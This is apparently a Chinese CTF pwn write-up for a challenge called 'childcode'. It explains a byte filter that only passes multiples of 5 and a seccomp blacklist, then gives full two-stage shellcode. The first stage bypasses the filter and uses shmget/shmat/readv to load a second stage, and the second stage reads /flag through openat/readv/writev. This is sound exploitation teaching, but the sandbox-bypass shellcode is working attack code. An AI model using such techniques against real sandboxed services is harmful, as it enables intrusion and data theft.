# childcode

## 题目分析

题目读入一段shellcode, 但对字节进行了校验:

```c
v14 = 0LL;
do
{
    if ( (unsigned __int8)(205 * shellcode_buf[v14]) > 0x33u )
    {
        write(1, "bad childcode\n", 0xEuLL);
        exit(1);
    }
    ++v14;
}  while ( v14 < v13 );
```

整理为表达式即为$(205 \times x) \pmod{256} \le 51$.

由于$(205 \times 5) \equiv 1 \pmod{256}$, 即在模256下, 5是205的模逆元, 则乘以205等于除以5.

则原表达式等价于$(x/5) \pmod{256} \le 51$. 即限制shellcode的每个字节必须是5的倍数.

题目对于shellcode缓冲区的权限设置为可读写不可执行, 然后通过mprotect将其改为可执行不可写:

```c
// void* mmap(void* addr, size_t length, int prot, int flags, int fd, off_t offset);
// prot: PROT_READ 0x1, PROT_WRITE 0x2, PROT_EXEC 0x4, RW
// flags: MAP_PRIVATE 0x2, MAP_ANONYMOUS 0x20, 私有匿名映射(不与任何文件关联)
shellcode_buf = mmap((buf << 12), 0x1000uLL, 3, 34, -1, 0LL);

// int mprotect(void* addr, size_t len, int prot);
// prot: PROT_READ 0x1, PROT_WRITE 0x2, PROT_EXEC 0x4, RX
mprotect(shellcode_buf, 0x1000uLL, 5)
```

接着开启seccomp沙箱:

```c
// int prctl(int option, unsigned long arg2...);
// option: PR_SET_SECCOMP 38, 禁止提权: 禁止该进程及其子进程通过 setuid 或 setgid 等位获取新的权限。这是开启 Seccomp 的前置条件(非 root 用户必须先设置这个才能开启 Seccomp)
prctl(38, 1LL, 0LL, 0LL, 0LL, a6, v7, v8);
// option: PR_SET_SECCOMP 22, 设置 seccomp 模式
// arg2: 
//   - SECCOMP_MODE_STRICT 1, STRICT模式, 只允许四个系统调用(read, write, exit, sigreturn)
//   - SECCOMP_MODE_FILTER 2, 使用 arg3 指定的 BPF 过滤器进行系统调用过滤
prctl(22, 2LL, &v7);
```

其中v7是一个黑名单BPF过滤器(过滤器结尾是`DEFAULT ALLOW`), 禁止了以下系统调用:

- execve (59)
- execveat (322)
- open (2)
- read (0)
- write (1)
- sendto (44)
- recvfrom (45)
- sendfile (40)
- brk (12)
- mprotect (10)
- mmap (9)
- munmap (11)
- mremap (25)

最后清空了除rax外的所有寄存器, 并跳转执行shellcode：

```asm
.text:00000000000013E3                 mov     rbx, 0DEADBEEFFACEB00Ch
.text:00000000000013ED                 mov     rcx, rbx
.text:00000000000013F0                 mov     rdx, rbx
.text:00000000000013F3                 mov     rsi, rbx
.text:00000000000013F6                 mov     rdi, rbx
.text:00000000000013F9                 mov     rsp, rbx
.text:00000000000013FC                 mov     rbp, rbx
.text:00000000000013FF                 mov     r8, rbx
.text:0000000000001402                 mov     r9, rbx
.text:0000000000001405                 mov     r10, rbx
.text:0000000000001408                 mov     r11, rbx
.text:000000000000140B                 mov     r12, rbx
.text:000000000000140E                 mov     r13, rbx
.text:0000000000001411                 mov     r14, rbx
.text:0000000000001414                 mov     r15, rbx
.text:0000000000001417                 pxor    xmm0, xmm0
.text:000000000000141B                 pxor    xmm1, xmm1
.text:000000000000141F                 pxor    xmm2, xmm2
.text:0000000000001423                 pxor    xmm3, xmm3
.text:0000000000001427                 pxor    xmm4, xmm4
.text:000000000000142B                 pxor    xmm5, xmm5
.text:000000000000142F                 pxor    xmm6, xmm6
.text:0000000000001433                 pxor    xmm7, xmm7
.text:0000000000001437                 pxor    xmm8, xmm8
.text:000000000000143C                 pxor    xmm9, xmm9
.text:0000000000001441                 pxor    xmm10, xmm10
.text:0000000000001446                 pxor    xmm11, xmm11
.text:000000000000144B                 pxor    xmm12, xmm12
.text:0000000000001450                 pxor    xmm13, xmm13
.text:0000000000001455                 pxor    xmm14, xmm14
.text:000000000000145A                 pxor    xmm15, xmm15
.text:000000000000145F                 jmp     rax
```

## exp

综上, 由于"/flag"字符串无法通过字节校验且栈地址又被清空, 而当前shellcode缓冲区同样不可写(mprotect系统调用需要先知道当前缓冲区地址, 由于到执行时只有rip里保存着该地址, 而又无法使用可以通过校验的字节将地址从rip中取出), 执行时写已不太可能, 显然要考虑二次读。

先额外申请一块RWX内存二次shellcode, 但mmap系统调用也被禁止, 考虑使用shmget/shmat组合, 先通过shmget申请一块共享内存, 然后通过shmat映射到当前进程地址空间, 最后使用readv二次读入shellcode(read系统调用被禁止):

- `int shmget(key_t key, size_t size, int shmflg)`: Shared Memory Get, 创建一个新的共享内存段，或者根据key值获取一个已存在的共享内存段的标识符 (ID)。这个 ID 是后续操作该共享内存段的关键。
  - key: 共享内存段的键值，用于标识一个全局唯一的共享内存段。通常使用`IPC_PRIVATE (0)`来创建一个新的私有共享内存段。
  - size: 共享内存段的大小，以字节为单位。
  - shmflg: 共享内存段的权限和标志。常见的权限标志包括 `IPC_CREAT` (如果不存在则创建) 和 `IPC_EXCL` (如果存在则失败)。这里的权限指访问权限, 通常以八进制表示，例如 0666 表示读写权限。
- `void *shmat(int shmid, const void *shmaddr, int shmflg)`: Shared Memory Attach, 将一个由`shmget`获取的共享内存段连接（或附加）到调用进程的虚拟地址空间中。连接成功后，进程就可以像访问普通内存一样访问这块共享内存。
  - shmid: 由`shmget`返回的共享内存段标识符。
  - shmaddr: 指定共享内存段要连接到本进程地址空间的地址。设置为NULL表示由系统选择一个合适的地址。
  - shmflg: 连接选项，包括地址对齐和**读写权限**等。通常设置为0表示默认行为。如果需要只读连接，可以使用`SHM_RDONLY(0x1000)`标志。如果需要可执行权限，可以使用`SHM_EXEC(0x8000)`标志。
- `ssize_t readv(int fd, const struct iovec *iov, int iovcnt)`: 读取数据到多个缓冲区, 从文件描述符fd中读取数据, 并将数据分散存储到由iov指向的多个缓冲区中。iovcnt指定了缓冲区的数量。
  - fd: 文件描述符, 例如标准输入为0.
  - iov: 指向iovec结构体数组的指针, 每个iovec结构体定义了一个缓冲区的起始地址和长度.
    - iov_base: 指向缓冲区的指针.
    - iov_len: 缓冲区的长度.
  - iovcnt: iovec结构体的数量.

可用(用到的)shellcode如下, 注意其中有些指令是通过`.byte`伪指令手动编码的, 因为pwntools使用的as汇编器会对使用的指令立即数长度类型进行优化, 导致生成的机器码不满足字节校验要求:

```python
usable_shellcode = """
        push rax
        push rbp
        pop rdi
        pop rdx
        
        inc ebx
        dec eax
        dec ebp

        .byte 0x05, 0x05, 0x00, 0x00, 0x00      # add eax, strict dword 5
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00   # imul edx, edx, strict dword 0

        .byte 0x32, 0xd7    # xor dl, bh
        .byte 0x32, 0xf0    # xor dh, al
        .byte 0x32,0xe6     # xor ah, dh      
 
        .byte 0x87, 0xC3    # xchg ebx, eax 
        xchg edi, edx
        xchg esi, esp
        xchg esi, eax
        xchg eax, ecx
                
        mov esi, 5
        mov ecx, 5

        syscall
                
        jmp rsi
"""
```

第一段shellcode如下, 通过shmget/shmat申请一块共享内存, 然后通过readv二次读入shellcode, 最后跳转执行:

```python
shellcode_1 = asm("""
        // clean the registers
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x87, 0xC3    # xchg ebx, eax
        xchg esi, eax
        mov esi, 0
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        xchg edi, edx
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        mov ecx, 0
                  
        // shmget(key=0, size=0x500, shmflg=0x3ff)
        mov esi, 0x500
        .byte 0x05, 0x00, 0xff, 0x00, 0x00      # add eax, strict dword 0xff00 
        .byte 0x87, 0xC3    # xchg ebx, eax 
        .byte 0x32, 0xd7    # xor dl, bh
        .byte 0x05, 0x05, 0x00, 0x00, 0x00      # add eax, strict dword 0x05
        dec eax
        dec eax
        .byte 0x32, 0xf0    # xor dh, al
        .byte 0x05, 0x1e, 0x00, 0x00, 0x00      # add eax, strict dword 0x1e
        dec eax
        dec eax
        dec eax
        dec eax
        syscall
                  
        // shmat(shmid=ret, shmaddr=0x50000, shmflg=0x8000)
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        .byte 0x32, 0xf0    # xor dh, al        
        .byte 0x32,0xe6     # xor ah, dh
        .byte 0x87, 0xC3    # xchg ebx, eax 
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        .byte 0x32, 0xd7    # xor dl, bh
        xchg edi, edx
        mov esi, 0
        xchg esi, eax 
        .byte 0x05, 0x82, 0x00, 0x00, 0x00      # add eax, strict dword 0x82
        dec eax
        dec eax
        .byte 0x32, 0xf0    # xor dh, al
        mov esi, 0
        xchg esi, eax 
        .byte 0x05, 0x1e, 0x00, 0x00, 0x00      # add eax, strict dword 0x1e
        mov esi, 0x50000
        syscall
        
        // readv(fd=0, iovec={iov_base=shmaddr, iov_len=0x500), iovcnt=1)
        mov esi, 0x50000
        xchg esi, esp
        pop rdx
        pop rdx
        mov esi, 0x500
        xchg esi, eax
        push rax  
        mov esi, 0x50000
        xchg esi, eax
        push rax 
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        xchg edi, edx  
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x05, 0xff, 0x00, 0x00, 0x00      # add eax, strict dword 0xff
        .byte 0x87, 0xC3    # xchg ebx, eax 
        inc ebx
        .byte 0x32, 0xd7    # xor dl, bh
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x05, 0x14, 0x00, 0x00, 0x00      # add eax, strict dword 0x14
        dec eax
        mov esi, 0x50000
        syscall 
        mov esi, 0x50000
        jmp rsi
""")
```

第二段shellcode如下, 使用替代版的orw(openat/readv/writev)获取flag并输出:

```python
shellcode_2 = asm("""
        // openat(dirfd, pathname="/flag", flags=0, mode=0)
        mov rax, 0x101
        mov rdi, 0
        lea rsi, [rip + flag]   
        mov rdx, 0
        mov r10, 0
        syscall
        
        // readv(fd=ret, iovec={iov_base=stack, iov_len=0x50}, iovcnt=1)
        mov rdi, rax
        pop rax
        pop rax
        push 0x100
        lea rsi, [rip + flag] 
        push rsi
        mov rsi, rsp
        mov rdx, 1
        mov rax, 0x13
        syscall

        // writev(fd=1, iovec={iov_base=stack, iov_len=0x50}, iovcnt=1)
        mov rdi, 1
        pop rax
        pop rax
        push 0x100
        lea rsi, [rip + flag] 
        push rsi
        mov rsi, rsp
        mov rdx, 1
        mov rax, 0x14
        syscall

        flag:
        .string "/flag"     
""")
```
